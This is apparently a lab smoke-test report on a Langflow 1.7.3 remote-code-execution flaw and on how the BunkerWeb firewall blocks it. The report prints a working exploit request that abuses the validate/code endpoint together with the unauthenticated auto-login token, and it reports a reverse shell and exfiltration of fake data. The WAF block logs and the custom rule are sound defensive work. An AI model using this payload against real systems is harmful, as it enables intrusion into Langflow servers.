# Host smoke-test results

Single-host run (attacker + victim on one machine, Docker Desktop on WSL2),
target `127.0.0.1`. Images: `langflowai/langflow:1.7.3`, `bunkerity/bunkerweb-all-in-one:1.6.1`.
These resolve the two research unknowns and give the BunkerWeb findings for the report.

## Resolved unknowns

- **Is 1.7.3 exploitable?** **Yes.** `/api/v1/version` → `1.7.3`; the exploit runs
  arbitrary commands via `validate/code`.
- **Does it work without authentication?** **Yes, effectively.** `validate/code`
  needs a bearer token, but affected images ship with **AUTO_LOGIN enabled**:
  `GET /api/v1/auto_login` returns a valid token with **no credentials**. With that
  free token the exploit succeeds. So: unauthenticated in practice.
- **Runs as root?** **No — correction.** The official 1.7.3 image runs as
  `uid=1000(user) gid=0(root) groups=0(root)` (non-root user, root *group*).
  Impact is still full RCE in the container, but the earlier "RCE as root"
  assumption was wrong and is corrected everywhere.

## How the code executes (verified)

`validate/code` compiles each function definition in an isolated namespace and
**evaluates its default arguments**. A self-contained default-arg `exec` that uses
only builtins and raises with the output reflects the result in `function.errors`:

```
POST /api/v1/validate/code   {"code": "def _lab(a=exec('raise Exception(\"MK\"+__import__(\"os\").popen(\"id\").read()+\"MK\")')):\n    pass\n"}
-> 200 {"imports":{"errors":[]},"function":{"errors":["MKuid=1000(user) gid=0(root) groups=0(root)\nMK"]}}
```

## Per-stage results (direct port :7860, no WAF)

| Stage | Result |
|-------|--------|
| Recon | PASS — Langflow 1.7.3, endpoint responds 200 |
| Execution (unauth) | PASS — `id` → `uid=1000(user) gid=0(root) groups=0(root)` |
| Reverse shell | PASS — `/bin/sh` connected back; live `id` + `SHELL_OK` received |
| Exfiltration | PASS — `fake_secrets.env` + `test_flow.json` retrieved (all `TEST-FAKE`) |

## BunkerWeb findings (WAF port :8080)

| Scenario | Result | Evidence |
|----------|--------|----------|
| Exploit payload, **default rules** | **BLOCKED (403)** | CRS anomaly rule `id 949110`, inbound anomaly score 8 ≥ 5 |
| Benign `validate/code`, default rules | ALLOWED (200) | so the default block is content-based, not route-based |
| Rapid multi-request exploit, default | also hits **429** | default rate-limiter (`limit_req`) |
| Exploit payload, **custom rule** | **BLOCKED (403)** | custom rule `id 100770` (`block_cve_2026_0770.conf`) |
| Benign UI (`/`, `/api/v1/version`), custom rule | ALLOWED (200) | normal use still works |

### Blocking log lines (captured)

Default CRS (anomaly scoring):
```
ModSecurity: Access denied with code 403 (phase 2). Matched "Operator `Ge' with parameter `5'
against variable `TX:BLOCKING_INBOUND_ANOMALY_SCORE' (Value: `8') [file ".../REQUEST-949-BLOCKING-EVALUATION.conf"]
[line "222"] [id "949110"] ... [uri "/api/v1/validate/code"]
```

Custom rule (route virtual-patch):
```
ModSecurity: Access denied with code 403 (phase 1). Matched "Operator `Contains' with parameter
`/api/v1/validate/code' against variable `REQUEST_URI' [file ".../modsec/block_cve_2026_0770.conf"]
[line "2"] [id "100770"] [msg "CVE-2026-0770 Langflow validate/code RCE blocked"] [tag "lab/cve-2026-0770"]
```

## Verdict

**GO.** Full chain works directly; BunkerWeb's **default rules already stop the
exploit** (anomaly score), and a targeted **custom rule** gives a clean route-level
virtual patch that still lets benign traffic through. Ready to port to the two VMs
(only the addresses change: `BIND_ADDR`/`SERVER_NAME` = victim VM IP, reverse-shell
`--lhost` = attacker VM IP).
